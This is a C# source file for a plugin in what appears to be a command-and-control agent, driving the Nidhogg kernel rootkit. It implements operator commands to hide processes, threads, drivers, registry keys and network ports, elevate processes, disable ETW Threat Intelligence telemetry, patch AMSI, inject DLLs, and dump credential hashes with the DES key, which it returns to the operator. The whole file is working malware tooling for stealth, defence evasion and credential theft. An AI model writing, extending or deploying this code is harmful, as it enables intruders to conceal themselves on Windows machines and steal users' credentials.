using System.Runtime.InteropServices;
using System.Text;
using System.Text.Json.Serialization;
using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;
using nidhogg;
using NidhoggCSharpApi;
using static NidhoggCSharpApi.NidhoggApi;

namespace Agent
{
    internal sealed class NidhoggHiddenPort
    {
        [JsonPropertyName("port")]
        public ushort Port { get; set; }

        [JsonPropertyName("remote")]
        public bool Remote { get; set; }

        [JsonPropertyName("type")]
        public string Type { get; set; } = string.Empty;
    }

    internal sealed class NidhoggCredential
    {
        [JsonPropertyName("username")]
        public string Username { get; set; } = string.Empty;

        [JsonPropertyName("domain")]
        public string Domain { get; set; } = string.Empty;

        [JsonPropertyName("encrypted_hash")]
        public string EncryptedHash { get; set; } = string.Empty;
    }

    internal sealed class NidhoggOutput
    {
        [JsonPropertyName("command")]
        public string Command { get; set; } = string.Empty;

        [JsonPropertyName("success")]
        public bool Success { get; set; }

        [JsonPropertyName("message")]
        public string Message { get; set; } = string.Empty;

        [JsonPropertyName("items")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public List<string>? Items { get; set; }

        [JsonPropertyName("ports")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public List<NidhoggHiddenPort>? Ports { get; set; }

        [JsonPropertyName("des_key")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? DesKey { get; set; }

        [JsonPropertyName("credentials")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public List<NidhoggCredential>? Credentials { get; set; }
    }

    [JsonSourceGenerationOptions(WriteIndented = false)]
    [JsonSerializable(typeof(NidhoggOutput))]
    internal partial class NidhoggJsonContext : JsonSerializerContext
    {
    }

    public class Plugin : IPlugin
    {
        public string Name => "nidhogg";
        private IMessageManager messageManager { get; set; }
        public Plugin(IMessageManager messageManager, IAgentConfig config, ILogger logger, ITokenManager tokenManager, ISpawner spawner, IPythonManager pythonManager)
        {
            this.messageManager = messageManager;
        }
        public async Task Execute(ServerJob job)
        {
            NidhoggArgs? args;
            try
            {
                args = WireJson.Deserialize<NidhoggArgs>(job.task.parameters);
            }
            catch (Exception e)
            {
                this.messageManager.WriteError(job.task.id, $"Failed to parse arguments: {e.Message}", "invalid_arguments");
                return;
            }

            if (args is null || string.IsNullOrWhiteSpace(args.command))
            {
                this.messageManager.WriteError(job.task.id, "Invalid or missing Nidhogg arguments.", "invalid_arguments");
                return;
            }

            try
            {
                using var nidhogg = new NidhoggApi();
                if (!nidhogg.IsConnected)
                {
                    this.messageManager.WriteError(job.task.id, nidhogg.LastErrorMessage, "driver_connection_failed");
                    return;
                }

                await this.HandleNidhoggCommand(nidhogg, args, job.task.id);
            }
            catch (Exception e)
            {
                this.messageManager.WriteError(job.task.id, e.Message, "nidhogg_error");
            }
        }

        private void WriteSuccess(string task_id, string command, string message, List<string>? items = null, List<NidhoggHiddenPort>? ports = null, string? desKey = null, List<NidhoggCredential>? credentials = null)
        {
            this.messageManager.WriteJson(
                task_id,
                new NidhoggOutput
                {
                    Command = command,
                    Success = true,
                    Message = message,
                    Items = items,
                    Ports = ports,
                    DesKey = desKey,
                    Credentials = credentials,
                },
                NidhoggJsonContext.Default.NidhoggOutput);
        }

        private async Task HandleNidhoggCommand(NidhoggApi api, NidhoggArgs args, string task_id)
        {
            string cmd = args.command.ToLowerInvariant();
            switch (cmd)
            {
                case "executescript":
                    await this.ExecuteNidhoggScript(api, args, task_id, cmd);
                    break;
                case "protectfile":
                    await this.ModifyFileProtections(api, args, task_id, true, cmd);
                    break;
                case "unprotectfile":
                    await this.ModifyFileProtections(api, args, task_id, false, cmd);
                    break;
                case "protectprocess":
                    await this.ModifyProcessProtections(api, args, task_id, true, cmd);
                    break;
                case "unprotectprocess":
                    await this.ModifyProcessProtections(api, args, task_id, false, cmd);
                    break;
                case "hideprocess":
                    await this.ModifyProcessVisibility(api, args, task_id, true, cmd);
                    break;
                case "unhideprocess":
                    await this.ModifyProcessVisibility(api, args, task_id, false, cmd);
                    break;
                case "elevateprocess":
                    await this.ModifyProcessElevation(api, args, task_id, cmd);
                    break;
                case "hidethread":
                    await this.ModifyThreadVisibility(api, args, task_id, true, cmd);
                    break;
                case "unhidethread":
                    await this.ModifyThreadVisibility(api, args, task_id, false, cmd);
                    break;
                case "protectthread":
                    await this.ModifyThreadProtection(api, args, task_id, true, cmd);
                    break;
                case "unprotectthread":
                    await this.ModifyThreadProtection(api, args, task_id, false, cmd);
                    break;
                case "protectregistrykey":
                    await this.ModifyRegistryKeyProtection(api, args, task_id, true, cmd);
                    break;
                case "unprotectregistrykey":
                    await this.ModifyRegistryKeyProtection(api, args, task_id, false, cmd);
                    break;
                case "hideregistrykey":
                    await this.ModifyRegistryKeyVisibility(api, args, task_id, true, cmd);
                    break;
                case "unhideregistrykey":
                    await this.ModifyRegistryKeyVisibility(api, args, task_id, false, cmd);
                    break;
                case "protectregistryvalue":
                    await this.ModifyRegistryValueProtection(api, args, task_id, true, cmd);
                    break;
                case "unprotectregistryvalue":
                    await this.ModifyRegistryValueProtection(api, args, task_id, false, cmd);
                    break;
                case "hideregistryvalue":
                    await this.ModifyRegistryValueVisibility(api, args, task_id, true, cmd);
                    break;
                case "unhideregistryvalue":
                    await this.ModifyRegistryValueVisibility(api, args, task_id, false, cmd);
                    break;
                case "enableetwti":
                    await this.NidhoggModifyEtwTi(api, task_id, true, cmd);
                    break;
                case "disableetwti":
                    await this.NidhoggModifyEtwTi(api, task_id, false, cmd);
                    break;
                case "hidedriver":
                    await this.NidhoggModifyDriverVisibility(api, args, task_id, true, cmd);
                    break;
                case "unhidedriver":
                    await this.NidhoggModifyDriverVisibility(api, args, task_id, false, cmd);
                    break;
                case "hidemodule":
                    await this.NidhoggModifyModuleVisibility(api, args, task_id, cmd);
                    break;
                case "hideport":
                    await this.NidhoggModifyPortVisibility(api, args, task_id, true, cmd);
                    break;
                case "unhideport":
                    await this.NidhoggModifyPortVisibility(api, args, task_id, false, cmd);
                    break;
                case "dumpcreds":
                    await this.NidhoggDumpCredentials(api, task_id, cmd);
                    break;
                case "injectdll":
                    await this.NidhoggDllInjection(api, args, task_id, cmd);
                    break;
                default:
                    this.messageManager.WriteError(task_id, $"Unknown command: {args.command}", "unknown_command");
                    break;
            }
        }

        private Task ExecuteNidhoggScript(NidhoggApi api, NidhoggArgs args, string task_id, string cmd)
        {
            if (string.IsNullOrWhiteSpace(args.script))
            {
                this.messageManager.WriteError(task_id, "Missing script payload.", "invalid_arguments");
                return Task.CompletedTask;
            }

            byte[] fileData;
            try
            {
                fileData = Misc.Base64DecodeToByteArray(args.script);
            }
            catch (Exception e)
            {
                this.messageManager.WriteError(task_id, $"Failed to decode script: {e.Message}", "invalid_base64");
                return Task.CompletedTask;
            }

            if (fileData.Length == 0)
            {
                this.messageManager.WriteError(task_id, "Script payload is empty.", "invalid_arguments");
                return Task.CompletedTask;
            }

            IntPtr dataPtr = Marshal.AllocHGlobal(fileData.Length);
            NidhoggApi.NidhoggErrorCodes error;
            try
            {
                Marshal.Copy(fileData, 0, dataPtr, fileData.Length);
                error = api.ExecuteScript(dataPtr, (uint)fileData.Length);
            }
            finally
            {
                if (dataPtr != IntPtr.Zero)
                {
                    Marshal.FreeHGlobal(dataPtr);
                }
            }

            if (error != NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS)
            {
                this.messageManager.WriteError(task_id, $"Failed to execute script: {error}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            WriteSuccess(task_id, cmd, "Script executed successfully.");
            return Task.CompletedTask;
        }

        private Task ModifyFileProtections(NidhoggApi api, NidhoggArgs args, string task_id, bool protect, string cmd)
        {
            NidhoggApi.NidhoggErrorCodes err = protect ? api.FileProtect(args.path) : api.FileUnprotect(args.path);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteError(task_id, $"Failed to {(protect ? "protect" : "unprotect")} file: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            string[] files = api.QueryFiles() ?? Array.Empty<string>();
            WriteSuccess(
                task_id,
                cmd,
                protect ? $"File protected: {args.path}" : $"File unprotected: {args.path}",
                items: new List<string>(files));
            return Task.CompletedTask;
        }

        private Task ModifyProcessProtections(NidhoggApi api, NidhoggArgs args, string task_id, bool protect, string cmd)
        {
            NidhoggApi.NidhoggErrorCodes err = protect ? api.ProcessProtect(args.id) : api.ProcessUnprotect(args.id);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteError(task_id, $"Failed to {(protect ? "protect" : "unprotect")} process: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            uint[] procs = api.QueryProtectedProcesses() ?? Array.Empty<uint>();
            WriteSuccess(
                task_id,
                cmd,
                protect ? $"Process protected: {args.id}" : $"Process unprotected: {args.id}",
                items: procs.Select(p => p.ToString()).ToList());
            return Task.CompletedTask;
        }

        private Task ModifyProcessVisibility(NidhoggApi api, NidhoggArgs args, string task_id, bool hide, string cmd)
        {
            NidhoggApi.NidhoggErrorCodes err = hide ? api.ProcessHide(args.id) : api.ProcessUnhide(args.id);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteError(task_id, $"Failed to {(hide ? "hide" : "unhide")} process: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            WriteSuccess(task_id, cmd, $"Successfully {(hide ? "hid" : "unhid")} process: {args.id}");
            return Task.CompletedTask;
        }

        private Task ModifyProcessElevation(NidhoggApi api, NidhoggArgs args, string task_id, string cmd)
        {
            NidhoggApi.NidhoggErrorCodes err = api.ProcessElevate(args.id);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteError(task_id, $"Failed to elevate process: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            WriteSuccess(task_id, cmd, $"Successfully elevated process: {args.id}");
            return Task.CompletedTask;
        }

        private Task ModifyThreadVisibility(NidhoggApi api, NidhoggArgs args, string task_id, bool hide, string cmd)
        {
            NidhoggApi.NidhoggErrorCodes err = hide ? api.ThreadHide(args.id) : api.ThreadUnhide(args.id);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteError(task_id, $"Failed to {(hide ? "hide" : "unhide")} thread: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            WriteSuccess(task_id, cmd, $"Successfully {(hide ? "hid" : "unhid")} thread: {args.id}");
            return Task.CompletedTask;
        }

        private Task ModifyThreadProtection(NidhoggApi api, NidhoggArgs args, string task_id, bool protect, string cmd)
        {
            NidhoggApi.NidhoggErrorCodes err = protect ? api.ThreadProtect(args.id) : api.ThreadUnprotect(args.id);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteError(task_id, $"Failed to {(protect ? "protect" : "unprotect")} thread: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            uint[] tids = api.QueryProtectedThreads() ?? Array.Empty<uint>();
            WriteSuccess(
                task_id,
                cmd,
                $"Successfully {(protect ? "protected" : "unprotected")} thread: {args.id}",
                items: tids.Select(t => t.ToString()).ToList());
            return Task.CompletedTask;
        }

        private Task ModifyRegistryKeyProtection(NidhoggApi api, NidhoggArgs args, string task_id, bool protect, string cmd)
        {
            NidhoggApi.NidhoggErrorCodes err = protect ? api.RegistryProtectKey(args.path) : api.RegistryUnprotectKey(args.path);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteError(task_id, $"Failed to {(protect ? "protect" : "unprotect")} key: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            string[] keys = api.QueryProtectedRegistryKeys() ?? Array.Empty<string>();
            WriteSuccess(
                task_id,
                cmd,
                $"Successfully {(protect ? "protected" : "unprotected")} key: {args.path}",
                items: new List<string>(keys));
            return Task.CompletedTask;
        }

        private Task ModifyRegistryKeyVisibility(NidhoggApi api, NidhoggArgs args, string task_id, bool hide, string cmd)
        {
            NidhoggApi.NidhoggErrorCodes err = hide ? api.RegistryHideKey(args.path) : api.RegistryUnhideKey(args.path);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteError(task_id, $"Failed to {(hide ? "hide" : "unhide")} key: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            string[] keys = api.QueryHiddenRegistryKeys() ?? Array.Empty<string>();
            WriteSuccess(
                task_id,
                cmd,
                $"Successfully {(hide ? "hid" : "unhid")} key: {args.path}",
                items: new List<string>(keys));
            return Task.CompletedTask;
        }

        private Task ModifyRegistryValueProtection(NidhoggApi api, NidhoggArgs args, string task_id, bool protect, string cmd)
        {
            NidhoggApi.NidhoggErrorCodes err = protect ? api.RegistryProtectValue(args.path, args.value) : api.RegistryUnprotectValue(args.path, args.value);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteError(task_id, $"Failed to {(protect ? "protect" : "unprotect")} value: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            var values = api.QueryProtectedRegistryValues() ?? new Dictionary<string, string>();
            WriteSuccess(
                task_id,
                cmd,
                $"Successfully {(protect ? "protected" : "unprotected")} value: {args.value} at: {args.path}",
                items: values.Select(kvp => $"{kvp.Key}={kvp.Value}").ToList());
            return Task.CompletedTask;
        }

        private Task ModifyRegistryValueVisibility(NidhoggApi api, NidhoggArgs args, string task_id, bool hide, string cmd)
        {
            NidhoggApi.NidhoggErrorCodes err = hide ? api.RegistryHideValue(args.path, args.value) : api.RegistryUnhideValue(args.path, args.value);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteError(task_id, $"Failed to {(hide ? "hide" : "unhide")} value: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            var values = api.QueryHiddenRegistryValues() ?? new Dictionary<string, string>();
            WriteSuccess(
                task_id,
                cmd,
                $"Successfully {(hide ? "hid" : "unhid")} value: {args.value} at: {args.path}",
                items: values.Select(kvp => $"{kvp.Key}={kvp.Value}").ToList());
            return Task.CompletedTask;
        }

        private Task NidhoggModifyEtwTi(NidhoggApi api, string task_id, bool enable, string cmd)
        {
            NidhoggApi.NidhoggErrorCodes err = api.EnableDisableEtwTi(enable);
            if (err != NidhoggErrorCodes.NIDHOGG_SUCCESS)
            {
                this.messageManager.WriteError(task_id, $"Failed to {(enable ? "enable" : "disable")} ETWTI: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            WriteSuccess(task_id, cmd, enable ? "ETWTI enabled." : "ETWTI disabled.");
            return Task.CompletedTask;
        }

        private Task NidhoggModifyDriverVisibility(NidhoggApi api, NidhoggArgs args, string task_id, bool hide, string cmd)
        {
            NidhoggApi.NidhoggErrorCodes err = hide ? api.HideDriver(args.path) : api.UnhideDriver(args.path);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteError(task_id, $"Failed to {(hide ? "hide" : "unhide")} driver: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            WriteSuccess(task_id, cmd, $"Successfully {(hide ? "hid" : "unhid")} driver: {args.path}");
            return Task.CompletedTask;
        }

        private Task NidhoggModifyAmsi(NidhoggApi api, NidhoggArgs args, string task_id, string cmd)
        {
            NidhoggApi.NidhoggErrorCodes err = api.AmsiBypass(args.id);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteError(task_id, $"Failed to patch AMSI: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            WriteSuccess(task_id, cmd, "AMSI patched successfully.");
            return Task.CompletedTask;
        }

        private Task NidhoggModifyModuleVisibility(NidhoggApi api, NidhoggArgs args, string task_id, string cmd)
        {
            NidhoggApi.NidhoggErrorCodes err = api.HideModule(args.id, args.path);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteError(task_id, $"Failed to modify module: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            WriteSuccess(task_id, cmd, $"Successfully hid module {args.path} in PID {args.id}.");
            return Task.CompletedTask;
        }

        private Task NidhoggModifyPortVisibility(NidhoggApi api, NidhoggArgs args, string task_id, bool hide, string cmd)
        {
            NidhoggApi.NidhoggErrorCodes err = hide
                ? api.HidePort((ushort)args.id, false, PortType.TCP)
                : api.UnhidePort((ushort)args.id, false, PortType.TCP);

            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteError(task_id, $"Failed to {(hide ? "hide" : "unhide")} port: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            var hiddenPorts = (api.QueryHiddenPorts() ?? Array.Empty<HiddenPort>())
                .Select(p => new NidhoggHiddenPort
                {
                    Port = p.Port,
                    Remote = p.Remote,
                    Type = p.Type == PortType.UDP ? "UDP" : "TCP",
                })
                .ToList();

            WriteSuccess(
                task_id,
                cmd,
                $"Successfully {(hide ? "hid" : "unhid")} port: {args.id}",
                ports: hiddenPorts);
            return Task.CompletedTask;
        }

        private Task NidhoggDumpCredentials(NidhoggApi api, string task_id, string cmd)
        {
            Credentials[] credentials;
            DesKeyInformation desKey;

            (credentials, desKey) = api.DumpCredentials();
            if (credentials == null)
            {
                string detail = string.IsNullOrEmpty(api.LastErrorMessage) ? "Failed to dump credentials." : api.LastErrorMessage;
                this.messageManager.WriteError(task_id, detail, "nidhogg_api_error");
                return Task.CompletedTask;
            }

            try
            {
                byte[] dataBytes = new byte[desKey.Size];
                if (desKey.Data != IntPtr.Zero && desKey.Size > 0)
                {
                    Marshal.Copy(desKey.Data, dataBytes, 0, (int)desKey.Size);
                }

                string desKeyHex = BitConverter.ToString(dataBytes).Replace("-", " ");
                var credList = new List<NidhoggCredential>();
                foreach (Credentials credential in credentials)
                {
                    string currentUsername = Marshal.PtrToStringUni(credential.Username.Buffer) ?? string.Empty;
                    string currentDomain = Marshal.PtrToStringUni(credential.Domain.Buffer) ?? string.Empty;
                    string currentEncryptedHash = Marshal.PtrToStringUni(credential.EncryptedHash.Buffer) ?? string.Empty;

                    byte[] hashBytes = Encoding.Unicode.GetBytes(currentEncryptedHash);
                    string hexString = BitConverter.ToString(hashBytes).Replace("-", " ");

                    credList.Add(new NidhoggCredential
                    {
                        Username = currentUsername,
                        Domain = currentDomain,
                        EncryptedHash = hexString,
                    });
                }

                WriteSuccess(
                    task_id,
                    cmd,
                    $"Dumped {credList.Count} credential(s).",
                    desKey: desKeyHex,
                    credentials: credList);
            }
            finally
            {
                if (desKey.Data != IntPtr.Zero)
                {
                    Marshal.FreeHGlobal(desKey.Data);
                }

                foreach (Credentials credential in credentials)
                {
                    if (credential.Username.Buffer != IntPtr.Zero)
                        Marshal.FreeHGlobal(credential.Username.Buffer);
                    if (credential.Domain.Buffer != IntPtr.Zero)
                        Marshal.FreeHGlobal(credential.Domain.Buffer);
                    if (credential.EncryptedHash.Buffer != IntPtr.Zero)
                        Marshal.FreeHGlobal(credential.EncryptedHash.Buffer);
                }
            }

            return Task.CompletedTask;
        }

        //Add support for specifying the type
        private Task NidhoggDllInjection(NidhoggApi api, NidhoggArgs args, string task_id, string cmd)
        {
            var err = api.DllInject(args.id, args.path, InjectionType.APCInjection);
            if (!err.Equals(NidhoggApi.NidhoggErrorCodes.NIDHOGG_SUCCESS))
            {
                this.messageManager.WriteError(task_id, $"Failed to inject dll: {err}", "nidhogg_api_error");
                return Task.CompletedTask;
            }

            WriteSuccess(task_id, cmd, $"Successfully injected {args.path} into {args.id}.");
            return Task.CompletedTask;
        }
    }
}
